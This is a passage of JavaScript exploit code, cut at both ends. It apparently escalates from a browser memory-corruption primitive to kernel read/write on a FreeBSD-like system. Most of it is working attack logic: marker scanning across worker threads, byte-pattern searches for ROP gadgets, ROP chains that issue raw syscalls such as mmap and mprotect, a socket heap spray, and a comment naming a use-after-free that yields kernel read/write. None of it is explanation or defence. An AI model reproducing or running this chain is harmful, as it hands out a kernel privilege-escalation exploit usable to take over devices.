                plog("X1408S-MC-ENUM","probes="+probes+" mapped="+mapped.length+" rvbad="+rvbad);
              }
              RW.setWindow(0x200000000n);
              var sLo=sentLo>>>0, sHi=sentHi>>>0;
              var foundD=0n, foundAt=0n, hits=0;
              var haveSock=ensureScanSock();
              var skipLow=0, skipPg=0;
              for(var mi=0;mi<mapped.length && !foundD;mi++){
                var pgA=mapped[mi];
                if(pgA<0x200400000n){ skipLow++; continue; }
                if(haveSock){
                  doSys(4,scanTxFd,pgA+0x220n,8n,0n,0n,22);
                  if(RW.read64(SCR)!==8n){ skipPg++; continue; }
                  doSys(3,scanRxFd,scanDrain,16n,0n,0n,22); RW.read64(SCR);
                }
                var winOff=Number(pgA-0x200000000n);
                var u32=new Uint32Array(srcView.buffer,winOff,0x1000);
                var foundOff=-1;
                if(u32[0x88]===sLo && u32[0x89]===sHi) foundOff=0x220;
                else {
                  for(var so=0; so<0x4000; so+=4){
                    var ui=so>>>2;
                    if(u32[ui]===sLo && u32[ui+1]===sHi){ foundOff=so; break; }
                  }
                }
                if(foundOff>=0){ hits++; foundD=pgA+BigInt(foundOff); foundAt=pgA; break; }
                if((mi%256)===0) plog("X1408S-SCANP","mi="+mi+" pg=0x"+pgA.toString(16)+" hits="+hits+" skip="+skipPg);
              }
              if(skipLow||skipPg) plog("X1408S-SKIP","skipLow="+skipLow+" skipPg="+skipPg+" sock="+haveSock);
              if(foundD) plog("X1408S-SCAN","sent=0x"+sLo.toString(16)+" hit d=0x"+foundD.toString(16)+" page=0x"+foundAt.toString(16)+" hits="+hits);
              else plog("X1408S-SCAN","sent=0x"+sLo.toString(16)+" nohit hits="+hits);
              return {o:0n,d:foundD};
            }
            async function workerProbe398(){
              var worker398=null, rpc398=null, markerArr=null, D=0n;
              try{
                plog("X1408S-WENTER","workerProbe start");
                try{ doSys(20,0n,0n,0n,0n,0n,pg398++); ourPid=RW.read32(SCR)>>>0; plog("X1408S-G-T0","getpid rv=0x"+ourPid.toString(16)+" pg="+pg398); }catch(e){ plog("X1408S-G-T0ERR",String(e)); }
                plog("X1408S-WORKER-SPAWN","url=./rpc_worker.js");
                try{ worker398=new Worker("./rpc_worker.js?v="+Date.now()); }catch(e){ plog("X1408S-WSPAWNERR",String(e)); return; }
                plog("X1408S-WORKER-SPAWNED","ok");
                keep.push(worker398);
                rpc398=makeRpc398(worker398);
                plog("X1408S-WORKER-PING","pong="+await rpc398("ping"));
                markerArr=await rpc398("init",0xc0de4e01,0x4eecafe0);
                keep.push(markerArr);
                var m0=markerArr[0]>>>0,m1=markerArr[1]>>>0,m2=markerArr[2]>>>0,m3=markerArr[3]>>>0;
                plog("X1408S-WORKER-INIT","m0=0x"+m0.toString(16)+" m1=0x"+m1.toString(16)+" m2=0x"+m2.toString(16)+" m3=0x"+m3.toString(16));
                if(m0!==0xc0de4e01||m1!==0x4eecafe0){ plog("X1408S-WORKER-INIT-FAIL","marker mismatch"); return; }
                var found=findMarkerD398(markerArr,0xc0de4e01,0x4eecafe0);
                D=found.d;
                plog("X1408S-WORKER-D","addr="+(D?"0x"+D.toString(16):"NOTFOUND")+" obj="+(found.o?"0x"+found.o.toString(16):"0"));
                if(!D){ plog("X1408S-WORKER-WALK","stop=marker-address"); return; }
                var ptrish398=function(v){ var hi=v>>32n,lo=v&0xffffffffn; return hi>0n&&hi<0x10000n&&(lo&7n)===0n; };
                var storage=RW.read64(D+0x10n);
                plog("X1408S-WORKER-WALK0","storage=0x"+storage.toString(16)+" ptr="+ptrish398(storage));
                if(!ptrish398(storage)){ plog("X1408S-WORKER-WALK","stop=storage"); return; }
                var cell398=RW.read64(storage+8n);
                if(!ptrish398(cell398)){ plog("X1408S-WORKER-WALK","stop=cell=0x"+cell398.toString(16)); return; }
                var bfly398=RW.read64(cell398+8n);
                if(!ptrish398(bfly398)){ plog("X1408S-WORKER-WALK","stop=butterfly=0x"+bfly398.toString(16)); return; }
                var wLeak=0n,wMaster=0n,wVictim=0n;
                for(var k=1;k<=8;k++){
                  var val=RW.read64(bfly398-BigInt(8*k));
                  if(!ptrish398(val)) continue;
                  var inl=RW.read64(val+0x10n), len=RW.read32(val+0x18n)>>>0;
                  var ilo=inl&0xffffffffn, ihi=inl>>32n;
                  if(ihi===0n&&ilo===2n){ if(!wLeak) wLeak=val; }
                  else if(ihi>0n&&len===6){ if(!wMaster) wMaster=val; }
                  else if(ihi>0n&&len===0x30){ if(!wVictim) wVictim=val; }
                }
                plog("X1408S-WORKER-WALK1","leak=0x"+wLeak.toString(16)+" master=0x"+wMaster.toString(16)+" victim=0x"+wVictim.toString(16));
                if(!wLeak||!wMaster||!wVictim){ plog("X1408S-WORKER-WALK","stop=objects-not-found"); return; }
                RW.write64(wMaster+0x10n,wVictim);
                var setupRet=await rpc398("setup",Number(wLeak&0xffffffffn),Number((wLeak>>32n)&0xffffffffn));
                plog("X1408S-WORKER-SETUP","ret="+JSON.stringify(setupRet));
                var arwRet=await rpc398("readU32",Number(D&0xffffffffn),Number((D>>32n)&0xffffffffn),4);
                plog("X1408S-WORKER-ARW","read="+arwRet.map(function(x){return "0x"+(x>>>0).toString(16);}).join(","));
                var pair398=function(x){ return BigInt(x[0]>>>0)+(BigInt(x[1]>>>0)<<32n); };
                RW.setWindow(0x800000000n);
                var bOff=Number(bse-0x800000000n), mLen=0x3ad0460;
                var mU8=new Uint8Array(srcView.buffer,bOff,mLen);
                var mU32=new Uint32Array(srcView.buffer,bOff,Math.floor(mLen/4));
                var mU16=new Uint16Array(srcView.buffer,bOff,Math.floor(mLen/2));
                var find4=function(pat){
                  var p4=(pat[0]|(pat[1]<<8)|(pat[2]<<16)|(pat[3]<<24))>>>0;
                  var idx=mU32.indexOf(p4);
                  while(idx>=0){
                    var bo=idx*4, ok=true;
                    for(var j=0;j<pat.length;j++){ if(mU8[bo+j]!==pat[j]){ ok=false; break; } }
                    if(ok) return bo;
                    idx=mU32.indexOf(p4,idx+1);
                  }
                  return -1;
                };
                var find3=function(pat){
                  var p2=(pat[0]|(pat[1]<<8))&0xffff;
                  var idx=mU16.indexOf(p2);
                  while(idx>=0){
                    var bo=idx*2;
                    if(mU8[bo+2]===pat[2]) return bo;
                    idx=mU16.indexOf(p2,idx+1);
                  }
                  return -1;
                };
                var find2=function(pat){
                  var p2=(pat[0]|(pat[1]<<8))&0xffff;
                  return mU16.indexOf(p2)*2;
                };
                var offRDI=find2([0x5f,0xc3]), offRSI=find2([0x5e,0xc3]), offRDX=find2([0x5a,0xc3]);
                var offRCX=find2([0x59,0xc3]), offRAX=find2([0x58,0xc3]), offLV=find2([0xc9,0xc3]);
                var offR8=find3([0x41,0x58,0xc3]), offR9=find3([0x41,0x59,0xc3]), offG5=find3([0x52,0x5c,0xc3]);
                var offXOR=find3([0x31,0xc0,0xc3]);
                var offR9a=find3([0x41,0x59,0xc3]);
                var offR9b=find3([0x47,0x59,0xc3]);
                var offR9c=find4([0x45,0x31,0xc9,0xc3]);
                plog("X1408S-R9","a="+offR9a+" b="+offR9b+" c="+offR9c);
                var p8b=RW.readBytes(bse+0x1761991n,16), p8h=""; for(var p8i=0;p8i<p8b.length;p8i++){ p8h+=(p8b[p8i]<16?"0":"")+p8b[p8i].toString(16); }
                plog("X1408S-G5A","xor="+offXOR+" p8="+p8h);
                var offMR=find4([0x48,0x89,0x07,0xc3]);
                var offG0=find4([0x48,0x8b,0x7e,0x30,0x48,0x8b,0x07,0xff,0x10]);
                var offG2=find4([0x55,0x48,0x89,0xe5,0x48,0x8b,0x07,0xff,0x50,0x10]);
                var offG3=find4([0x48,0x8b,0x78,0x08,0x48,0x8b,0x07,0xff,0x50,0x20]);
                var offG1=-1, offG4=-1, pivSp=0;
                var tail4=(0x48|(0x8b<<8)|(0x07<<16)|(0xff<<24))>>>0;
                var gi=mU32.indexOf(tail4);
                while(gi>=0){
                  var gb=gi*4;
                  if(offG1<0 && gb>=1 && mU8[gb-1]===0x58 && mU8[gb+4]===0x60 && mU8[gb+5]===0x18) offG1=gb-1;
                  if(offG4<0 && gb>=8 && mU8[gb+4]===0x50 && mU8[gb+5]===0x10 && mU8[gb-4]===0x48 && mU8[gb-3]===0x8b && mU8[gb-2]===0x50){
                    offG4=gb-4; pivSp=mU8[gb-1];
                  }
                  gi=mU32.indexOf(tail4,gi+1);
                }
                plog("X1408S-SCAN4","RDI="+offRDI+" RSI="+offRSI+" RDX="+offRDX+" RCX="+offRCX+" RAX="+offRAX+" R8="+offR8+" R9="+offR9+" LV="+offLV+" MR="+offMR);
                plog("X1408S-SCAN4B","G0="+offG0+" G1="+offG1+" G2="+offG2+" G3="+offG3+" G4="+offG4+" sp=0x"+pivSp.toString(16)+" G5="+offG5);
                var patG4B=[0x48,0x8b,0x50,0x08,0x48,0x8b,0x07,0x48,0x8d,0x7d,0xb8,0xff,0x90,0xe0,0x00,0x00,0x00];
                var offG4B=-1;
                var p4b=(patG4B[0]|(patG4B[1]<<8)|(patG4B[2]<<16)|(patG4B[3]<<24))>>>0;
                var ib=mU32.indexOf(p4b);
                while(ib>=0){
                  var bb=ib*4, okb=true;
                  for(var jb=0;jb<patG4B.length;jb++){ if(mU8[bb+jb]!==patG4B[jb]){ okb=false; break; } }
                  if(okb){ offG4B=bb; break; }
                  ib=mU32.indexOf(p4b,ib+1);
                }
                plog("X1408S-SCAN4C","G4B="+offG4B);
                var allOk=offRDI>=0&&offRSI>=0&&offRDX>=0&&offLV>=0&&offMR>=0&&offG0>=0&&offG1>=0&&offG2>=0&&offG3>=0&&offG4B>=0&&offG5>=0&&offXOR>=0;
                if(allOk){
                  var G={};
                  G.POP_RDI=bse+BigInt(offRDI); G.POP_RSI=bse+BigInt(offRSI); G.POP_RDX=bse+BigInt(offRDX);
                  G.POP_RCX=bse+BigInt(offRCX); G.POP_RAX=bse+BigInt(offRAX); G.POP_R8=bse+BigInt(offR8);
                  G.POP_R9=bse+BigInt(offR9); G.LEAVE=bse+BigInt(offLV); G.MRDIAX=bse+BigInt(offMR);
                  G.G5=bse+BigInt(offG5); G.G0=bse+BigInt(offG0); G.G1=bse+BigInt(offG1);
                  G.G2=bse+BigInt(offG2); G.G3=bse+BigInt(offG3); G.G4=bse+BigInt(offG4B);
                  G.POP_R8=bse+0x1761991n; G.XOR=bse+BigInt(offXOR);
                  G.POP_R9=(offR9b>=0?bse+BigInt(offR9b):(offR9a>=0?bse+BigInt(offR9a):0n));
                  var cmdDce=0xc0588212n;
                  var PAD=baseAddr+0x1c00n;
                  var A0=baseAddr+0x3ff8n, A1=PAD+0x000n, FLG2=PAD+0x080n, RDY2=PAD+0x088n, DONE1=PAD+0x090n, OLEN=PAD+0x0a0n, FLGW=PAD+0x0c0n, RBUF=PAD+0x100n;
                  var zR=function(addr,n){ for(var zi=0;zi<n;zi+=8) RW.write64(addr+BigInt(zi),0); };
                  var busyWait=function(ms){ var t=performance.now()+ms; while(performance.now()<t){} };
                  var makeWorkerRig=async function(rpcObj, wobj, sentLo, sentHi, tag){
                    await rpcObj("ping");
                    var ma=await rpcObj("init",sentLo, sentHi);
                    keep.push(ma);
                    plog("X1408S-INIT",tag+" ma0=0x"+(ma[0]>>>0).toString(16)+" ma1=0x"+(ma[1]>>>0).toString(16)+" ma2=0x"+(ma[2]>>>0).toString(16));
                    if((ma[0]>>>0)!==(sentLo>>>0)||(ma[1]>>>0)!==(sentHi>>>0)) throw new Error(tag+" init mismatch");
                    var f=findMarkerD398(ma,sentLo,sentHi);
                    var Dx=f.d;
                    if(!Dx) throw new Error(tag+" marker notfound");
                    var storage=RW.read64(Dx+0x10n);
                    var cell=RW.read64(storage+8n);
                    var bfly=RW.read64(cell+8n);
                    var wL=0n,wM=0n,wV=0n;
                    var ptrish=function(v){ var hi=v>>32n,lo=v&0xffffffffn; return hi>0n&&hi<0x10000n&&(lo&7n)===0n; };
                    for(var kk=1;kk<=8;kk++){
                      var val=RW.read64(bfly-BigInt(8*kk));
                      if(!ptrish(val)) continue;
                      var inl=RW.read64(val+0x10n), len=RW.read32(val+0x18n)>>>0;
                      var ilo=inl&0xffffffffn, ihi=inl>>32n;
                      if(ihi===0n&&ilo===2n){ if(!wL) wL=val; }
                      else if(ihi>0n&&len===6){ if(!wM) wM=val; }
                      else if(ihi>0n&&len===0x30){ if(!wV) wV=val; }
                    }
                    plog("X1408S-RIG-WALK",tag+" D=0x"+Dx.toString(16)+" leak=0x"+wL.toString(16)+" master=0x"+wM.toString(16)+" victim=0x"+wV.toString(16));
                    if(!wL||!wM||!wV) throw new Error(tag+" walk failed");
                    RW.write64(wM+0x10n,wV);
                    var setupRet=await rpcObj("setup",Number(wL&0xffffffffn),Number((wL>>32n)&0xffffffffn));
                    var arwRet=await rpcObj("readU32",Number(Dx&0xffffffffn),Number((Dx>>32n)&0xffffffffn),4);
                    plog("X1408S-RIG-ARW",tag+" setup="+JSON.stringify(setupRet)+" read="+arwRet.map(function(x){return "0x"+(x>>>0).toString(16);}).join(","));
                    var arm=await rpcObj("armPivot",Number(G.G0&0xffffffffn),Number((G.G0>>32n)&0xffffffffn));
                    var cx=await rpcObj("makeCtx",0x10000);
                    var rig={rpc:rpcObj,S:pair398(cx.S),P:pair398(cx.P),K:pair398(cx.K),F:pair398(cx.F),D:Dx,size:65536};
                    RW.write64(rig.S+0x00n,G.G1); RW.write64(rig.S+0x08n,rig.P); RW.write64(rig.S+0x10n,G.G3); RW.write64(rig.S+0x18n,G.G2);
                    RW.write64(rig.P+0x00n,rig.P); RW.write64(rig.P+0x20n,G.G4); RW.write64(rig.P+0xe0n,G.G5);
                    plog("X1408S-RIG",tag+" S=0x"+rig.S.toString(16)+" P=0x"+rig.P.toString(16)+" K=0x"+rig.K.toString(16)+" F=0x"+rig.F.toString(16));
                    return rig;
                  };
                  var arm1=await rpc398("armPivot",Number(G.G0&0xffffffffn),Number((G.G0>>32n)&0xffffffffn));
                  var cx1=await rpc398("makeCtx",0x20000);
                  var rig1={rpc:rpc398,S:pair398(cx1.S),P:pair398(cx1.P),K:pair398(cx1.K),F:pair398(cx1.F),D:0n,size:131072};
                  RW.write64(rig1.S+0x00n,G.G1); RW.write64(rig1.S+0x08n,rig1.P); RW.write64(rig1.S+0x10n,G.G3); RW.write64(rig1.S+0x18n,G.G2);
                  RW.write64(rig1.P+0x00n,rig1.P); RW.write64(rig1.P+0x20n,G.G4); RW.write64(rig1.P+0xe0n,G.G5);
                  plog("X1408S-RIG","w1 S=0x"+rig1.S.toString(16)+" P=0x"+rig1.P.toString(16)+" K=0x"+rig1.K.toString(16)+" F=0x"+rig1.F.toString(16)+" arm=0x"+arm1.exec[1].toString(16)+"_"+arm1.exec[0].toString(16));
                  plog("X1408S-W1-READY","worker1 rig ready");
                  var w2=null, rpc402=null, rig2=null;
                  var w2pairs=[[0x1337beef,0x4242cafe],[0x2b2b2b2b,0x51515151],[0x6a6a6a6a,0x23232323]];
                  for(var w2i=0; w2i<w2pairs.length && !rig2; w2i++){
                    try{
                      w2=new Worker("./rpc_worker.js?v="+Date.now()); keep.push(w2);
                      rpc402=makeRpc398(w2);
                      rig2=await makeWorkerRig(rpc402,w2,w2pairs[w2i][0],w2pairs[w2i][1],"w2_"+w2i);
                    }catch(e){ plog("X1408S-W2TRY","i="+w2i+" err="+String(e)); }
                  }
                  if(!rig2) throw new Error("w2 failed all tries");
                  plog("X1408S-W2-READY","worker2 rig ready");
                  var wireWorkerRig=async function(rpcObj, sentLo, sentHi, tag, Dx){
                    if(!Dx) throw new Error(tag+" marker notfound");
                    var storage=RW.read64(Dx+0x10n);
                    var cell=RW.read64(storage+8n);
                    var bfly=RW.read64(cell+8n);
                    var wL=0n,wM=0n,wV=0n;
                    var ptrish=function(v){ var hi=v>>32n,lo=v&0xffffffffn; return hi>0n&&hi<0x10000n&&(lo&7n)===0n; };
                    for(var kk=1;kk<=8;kk++){
                      var val=RW.read64(bfly-BigInt(8*kk));
                      if(!ptrish(val)) continue;
                      var inl=RW.read64(val+0x10n), len=RW.read32(val+0x18n)>>>0;
                      var ilo=inl&0xffffffffn, ihi=inl>>32n;
                      if(ihi===0n&&ilo===2n){ if(!wL) wL=val; }
                      else if(ihi>0n&&len===6){ if(!wM) wM=val; }
                      else if(ihi>0n&&len===0x30){ if(!wV) wV=val; }
                    }
                    if(!wL||!wM||!wV) throw new Error(tag+" walk failed");
                    RW.write64(wM+0x10n,wV);
                    var setupRet=await rpcObj("setup",Number(wL&0xffffffffn),Number((wL>>32n)&0xffffffffn));
                    var arwRet=await rpcObj("readU32",Number(Dx&0xffffffffn),Number((Dx>>32n)&0xffffffffn),4);
                    var arm=await rpcObj("armPivot",Number(G.G0&0xffffffffn),Number((G.G0>>32n)&0xffffffffn));
                    var cx=await rpcObj("makeCtx",0x10000);
                    var rig={rpc:rpcObj,S:pair398(cx.S),P:pair398(cx.P),K:pair398(cx.K),F:pair398(cx.F),D:Dx,size:65536};
                    RW.write64(rig.S+0x00n,G.G1); RW.write64(rig.S+0x08n,rig.P); RW.write64(rig.S+0x10n,G.G3); RW.write64(rig.S+0x18n,G.G2);
                    RW.write64(rig.P+0x00n,rig.P); RW.write64(rig.P+0x20n,G.G4); RW.write64(rig.P+0xe0n,G.G5);
                    return rig;
                  };
                  var scanMarkersAll=async function(list){
                    var VEC=baseAddr+0x3000n;
                    var start=0x200000000n, end=0x212000000n, PAGE=0x4000n;
                    var mapped=[];
                    var probes=0, rvbad=0;
                    for(var pg=start; pg<end; pg+=PAGE){
                      RW.write64(VEC,0); RW.write64(VEC+8n,0);
                      doSys(78,pg,PAGE,VEC,0n,0n,22);
                      if(RW.read64(SCR)===0n){ if(RW.read8(VEC)&1) mapped.push(pg); } else rvbad++;
                      probes++;
                      if((probes%4096)===0) plog("X1408S-MCENUM","i="+probes+" m="+mapped.length);
                    }
                    plog("X1408S-MC-ENUM","probes="+probes+" mapped="+mapped.length+" rvbad="+rvbad);
                    RW.setWindow(0x200000000n);
                    var haveSock=ensureScanSock();
                    var want={};
                    for(var i=0;i<list.length;i++){ want[(list[i].lo>>>0)+":"+(list[i].hi>>>0)]=i; }
                    var res=new Array(list.length).fill(0n);
                    var found=0;
                    for(var mi=0; mi<mapped.length && found<list.length; mi++){
                      var pgA=mapped[mi];
                      if(pgA<0x200400000n) continue;
                      if(haveSock){
                        doSys(4,scanTxFd,pgA+0x220n,8n,0n,0n,22);
                        if(RW.read64(SCR)!==8n) continue;
                        doSys(3,scanRxFd,scanDrain,16n,0n,0n,22); RW.read64(SCR);
                      }
                      var off=Number(pgA-0x200000000n)+0x220;
                      var u32=new Uint32Array(srcView.buffer,off,2);
                      var key=(u32[0]>>>0)+":"+(u32[1]>>>0);
                      var wi=want[key];
                      if(wi!==undefined && res[wi]===0n){ res[wi]=pgA+0x220n; found++; }
                    }
                    plog("X1408S-MC-FOUND","found="+found+"/"+list.length);
                    return res;
                  };
                  var PARK_N=36;
                  var parkSpecs=new Array(PARK_N);
                  await Promise.all(Array.apply(null,{length:PARK_N}).map(function(_,piw){
                    return (async function(){
                      var ww=new Worker("./rpc_worker.js?v="+Date.now()); keep.push(ww);
                      var rc=makeRpc398(ww);
                      await rc("ping");
                      var lo=(0x50000000 + piw*0x20000)>>>0, hi=(0x60000000 + piw*0x20000)>>>0;
                      var ma=await rc("init",lo,hi); keep.push(ma);
                      if((ma[0]>>>0)!==lo || (ma[1]>>>0)!==hi){ plog("X1408S-PINITBAD","i="+piw); }
                      parkSpecs[piw]={w:ww, rpc:rc, lo:lo, hi:hi, tag:"p"+piw};
                    })();
                  }));
                  plog("X1408S-PSPAWN-DONE","n="+parkSpecs.length);
                  var md=await scanMarkersAll(parkSpecs);
                  var parkWorkers=[];
                  var __wireRes=new Array(parkSpecs.length);
                  await Promise.all(parkSpecs.map(function(ps,piw2){
                    if(!md[piw2]){ plog("X1408S-PMISS","i="+piw2); return Promise.resolve(); }
                    return (async function(){
                      try{
                        var rg=await wireWorkerRig(ps.rpc, ps.lo, ps.hi, ps.tag, md[piw2]);
                        __wireRes[piw2]={rig:rg, sLo:Number(rg.S&0xffffffffn), sHi:Number((rg.S>>32n)&0xffffffffn)};
                      }catch(e){ plog("X1408S-PWIREERR","i="+piw2+" err="+String(e)); }
                    })();
                  }));
                  for(var piw3=0; piw3<__wireRes.length; piw3++){ if(__wireRes[piw3]) parkWorkers.push(__wireRes[piw3]); }
                  plog("X1408S-PARKSREADY","n="+parkWorkers.length);
                  var s2Lo=Number(rig2.S&0xffffffffn), s2Hi=Number((rig2.S>>32n)&0xffffffffn);
                  var wBuildCalls=function(rig,calls,startAddr,doneAddr,finalSave,delayCalls){
                    var insts=[];
                    if(startAddr){ insts.push(G.POP_RAX); insts.push(1n); insts.push(G.POP_RDI); insts.push(startAddr); insts.push(G.MRDIAX); }
                    var dc=delayCalls|0;
                    var gpid=mp+4736n;
                    for(var di=0;di<dc;di++) insts.push(gpid);
                    var ag=[G.POP_RDI,G.POP_RSI,G.POP_RDX,G.POP_RCX,G.POP_R8,G.POP_R9];
                    var targetParity=-1;
                    for(var ci=0;ci<calls.length;ci++){
                      var call=calls[ci];
                      if(targetParity>=0 && ((insts.length&1)!==targetParity)) insts.push(G.XOR);
                      for(var ai=0;ai<call.args.length;ai++){ insts.push(ag[ai]); insts.push(call.args[ai]); }
                      if(targetParity<0) targetParity=insts.length&1;
                      if(call.rax!==undefined){ insts.push(G.XOR); insts.push(G.POP_RAX); insts.push(BigInt(call.rax)); }
                      insts.push(call.raw!==undefined ? BigInt(call.raw) : (mp+BigInt(SYSOFF[call.num])));
                      if(call.save){ insts.push(G.POP_RDI); insts.push(call.save); insts.push(G.MRDIAX); }
                    }
                    var fsAddr=(finalSave!==undefined)?finalSave:rig.F;
                    insts.push(G.POP_RDI); insts.push(fsAddr); insts.push(G.MRDIAX);
                    if(doneAddr){ insts.push(G.POP_RAX); insts.push(1n); insts.push(G.POP_RDI); insts.push(doneAddr); insts.push(G.MRDIAX); }
                    insts.push(G.POP_RAX); insts.push(0xan); insts.push(G.LEAVE);
                    var at=(rig.size||0x2000)-8*insts.length;
                    // align first call target: find its targetIdx = its args*2 + possible XOR/start addr offset; recompute simple: align first syscall ret slot to 16
                    // chain_afunix aligns targetIdx; our targetIdx0 = (startAddr?5:0) - (XOR before first? none) + 2*args0
                    var tIdx0=(startAddr?5:0)+dc+2*calls[0].args.length+(calls[0].rax!==undefined?3:0);
                    if((((rig.K+BigInt(at)+8n*BigInt(tIdx0))&0xfn)!==0n)) at-=8;
                    for(var ii=0;ii<insts.length;ii++) RW.write64(rig.K+BigInt(at+8*ii),BigInt(insts[ii]));
                    RW.write64(rig.P+0x08n,rig.K+BigInt(at));
                    return at;
                  };
                  var s1Lo=Number(rig1.S&0xffffffffn), s1Hi=Number((rig1.S>>32n)&0xffffffffn);
                  var s2Lo=Number(rig2.S&0xffffffffn), s2Hi=Number((rig2.S>>32n)&0xffffffffn);
                  // x633: DCE ctx UAF -> dup2(fd,191) fdgrowtable(192)=0x6d0 bucket7 -> fd_ofiles fake file -> kernel R/W
                  var P=0x4000n,F=0x4200n;
                  var SHELL_UC=0x6400n, NOOP_UC=0x6800n, MB=PAD+0x1e60n;
                  var put64b=function(b,o,v){ v=BigInt(v); for(var i=0;i<8;i++) b[o+i]=Number((v>>BigInt(8*i))&0xffn); };
                  var put32b=function(b,o,v){ b[o]=v&0xff; b[o+1]=(v>>>8)&0xff; b[o+2]=(v>>>16)&0xff; b[o+3]=(v>>>24)&0xff; };
                  var wrChunk=async function(addr,bytes){
                    var arr=bytes.slice(); while(arr.length<48) arr.push(0); if(arr.length>48) throw new Error("chunk too big");
                    var w=[]; for(var i=0;i<48;i+=4){ w.push((arr[i]|(arr[i+1]<<8)|(arr[i+2]<<16)|(arr[i+3]<<24))>>>0); }
                    await rig1.rpc("writeU32",Number(addr&0xffffffffn),Number((addr>>32n)&0xffffffffn),w);
                  };
                  var rdLow=async function(addr,count){ return await rig1.rpc("readU32",Number(addr&0xffffffffn),Number((addr>>32n)&0xffffffffn),count); };
                  // DCE preamble: valid ptr + 0xc0308207 create
                  SYSOFF[999]=-0x5a70n;
                  var MBUF=PAD+0x980n;
                  RW.write64(MBUF,0x1122334455667788n);
                  var runErr=async function(rig,sl,sh,tag,cmd,setup,timeoutMs){
                    zR(A1,0x60); setup();
                    RW.write32(DONE1,0); RW.write64(rig.F,0); RW.write64(rig.F+0x38n,0);
                    wBuildCalls(rig,[{num:54,args:[fd398,cmd,A1],save:rig.F},{num:999,args:[],save:rig.F+0x38n}],0n,DONE1,rig.F+0x30n,0);
                    var t0=Date.now();
                    var rr=await Promise.race([rig.rpc("fire",sl,sh), new Promise(function(res){setTimeout(function(){res({timeout:true});},timeoutMs||900);})]);
                    var dt=Date.now()-t0;
                    var rv=RW.read64(rig.F), ep=RW.read64(rig.F+0x38n), ev="n/a";
                    if(ep>0x1000n && ep<0x800000000000n){ try{ ev=String(RW.read32(ep)); }catch(e){ ev="rderr:"+e; } }
                    plog("X1408S-CMD",tag+" dt="+dt+" to="+((rr&&rr.timeout)?"1":"0")+" rv=0x"+rv.toString(16)+" errno="+ev);
                    return {rv:rv,timeout:!!(rr&&rr.timeout),dt:dt};
                  };
                  var sub0setup=function(){
                    RW.write32(A1,0); RW.write64(A1+8n,0); RW.write64(A1+0x10n,0); RW.write64(A1+0x18n,0);
                    RW.write64(A1+0x20n,MBUF); RW.write64(A1+0x28n,0);
                  };
                  await runErr(rig2,s2Lo,s2Hi,"sub0_validptr",0xc0308203n,sub0setup,1500);
                  // map low page P and build fake file / fileops / chain / trapframe / user stub
                  RW.write64(rig2.F,0n);
                  wBuildCalls(rig2,[{num:477,args:[P,0x100000n,7n,0x1012n,-1n,0n],save:rig2.F}],0n,0n,rig2.F+0x30n,0);
                  await rig2.rpc("fire",s2Lo,s2Hi);
                  var maprv=RW.read64(rig2.F);
                  plog("X1408S-MAP","rv=0x"+maprv.toString(16));
                  if(maprv!==P){ plog("X1408S-FAIL","map"); return; }
                  var PAY=0n;
                  try{
                    RW.write64(rig2.F,0n);
                    wBuildCalls(rig2,[{num:477,args:[0n,0x200000n,7n,0x1002n,-1n,0n],save:rig2.F}],0n,0n,rig2.F+0x30n,0);
                    await rig2.rpc("fire",s2Lo,s2Hi);
                    PAY=RW.read64(rig2.F);
                    if(!(PAY>0x10000n && PAY<0x800000000000n)){
                      RW.write64(rig2.F,0n);
                      wBuildCalls(rig2,[{num:477,args:[0n,0x200000n,3n,0x1002n,-1n,0n],save:rig2.F}],0n,0n,rig2.F+0x30n,0);
                      await rig2.rpc("fire",s2Lo,s2Hi);
                      PAY=RW.read64(rig2.F);
                      if(PAY>0x10000n && PAY<0x800000000000n){
                        RW.write64(rig2.F,0n);
                        wBuildCalls(rig2,[{num:74,args:[PAY,0x200000n,7n,0n,0n,0n],save:rig2.F}],0n,0n,rig2.F+0x30n,0);
                        await rig2.rpc("fire",s2Lo,s2Hi);
                      } else { PAY=0n; }
                    }
                  }catch(e){ PAY=0n; }
                  plog("X1408S-PAYMAP","pay=0x"+PAY.toString(16));
                  // safe fileops table at 0x7000: every slot returns 0 (NOOP_UC)
                  var SAFE_OPS=0x7000n;
                  var soArr=new Array(48).fill(0); for(var so6=0;so6<6;so6++) put64b(soArr,so6*8,NOOP_UC);
                  for(var soAddr=SAFE_OPS; soAddr<SAFE_OPS+0x200n; soAddr+=0x30n) await wrChunk(soAddr,soArr);
                  // safe fake struct file on every idx*0x4000 page (idx 2..12)
                  for(var sfk=2; sfk<=64; sfk++){
                    var sfa=BigInt(sfk)*0x4000n;
                    var sf=new Array(48).fill(0); put64b(sf,0x08,SAFE_OPS); put32b(sf,0x24,3); put32b(sf,0x28,1);
                    await wrChunk(sfa,sf);
                  }
                  var f0=new Array(48).fill(0); for(var ff0=0;ff0<6;ff0++) put64b(f0,ff0*8,NOOP_UC); await wrChunk(F,f0);
                  for(var rb0=0; rb0<2040; rb0++) RW.write8(RBUF+BigInt(rb0),0);
                  RW.write8(RBUF+1n,254); RW.write8(RBUF+3n,127);
                  RW.write32(OLEN,2040);
                  var sprayFds=[], sprayCalls=[];
                  for(var sfi=0; sfi<80; sfi++){
                    doSys(97,28n,2n,0n,0n,0n,pg398++);
                    var sfd=RW.read64(SCR);
                    if(sfd>=0n && sfd<0x1000n){ sprayFds.push(sfd); sprayCalls.push({num:105,args:[sfd,41n,51n,RBUF,2040n]}); }
                  }
                  plog("X1408S-SPRAY","n="+sprayFds.length+" last=0x"+(sprayFds.length?sprayFds[sprayFds.length-1].toString(16):"0"));
                  var RLB=PAD+0xb80n;
                  RW.write64(RLB,192n); RW.write64(RLB+8n,192n);
                  doSys(195,8n,RLB,0n,0n,0n,pg398++);
                  plog("X1408S-SETRL","rv=0x"+RW.read64(SCR).toString(16));
                  doSys(194,8n,RLB,0n,0n,0n,pg398++);
                  plog("X1408S-GETRL","rv=0x"+RW.read64(SCR).toString(16)+" cur="+RW.read64(RLB).toString()+" max="+RW.read64(RLB+8n).toString());
                  var pIdx=[];
                  var pFirst=-1;
                  for(var pc=0; pc<24; pc++){
                    zR(U398,0x60);
                    RW.write32(U398,0);
                    RW.write32(U398+4n, 0x40+pc);
                    doSys(54, fd398, cmdDce, U398, 0n, 0n, pg398++);
                    var prvP=RW.read64(SCR);
                    var pxx=RW.read64(U398+8n);
                    var pxi=(prvP===0n) ? Number(pxx/0x4000n) : -1;
                    if(pFirst<0) pFirst=pxi;
                    pIdx.push(pxi);
                    if(pxi>=16) break;
                  }
                  plog("X1408S-PERS","n="+pIdx.length+" first="+pFirst+" idx="+pIdx.join(","));
                  if(pIdx.length===0 || pIdx[pIdx.length-1]!==16){ plog("X1408S-ABORT","pers"); return; }
                  var highMap=[];
                  var highOk=true;
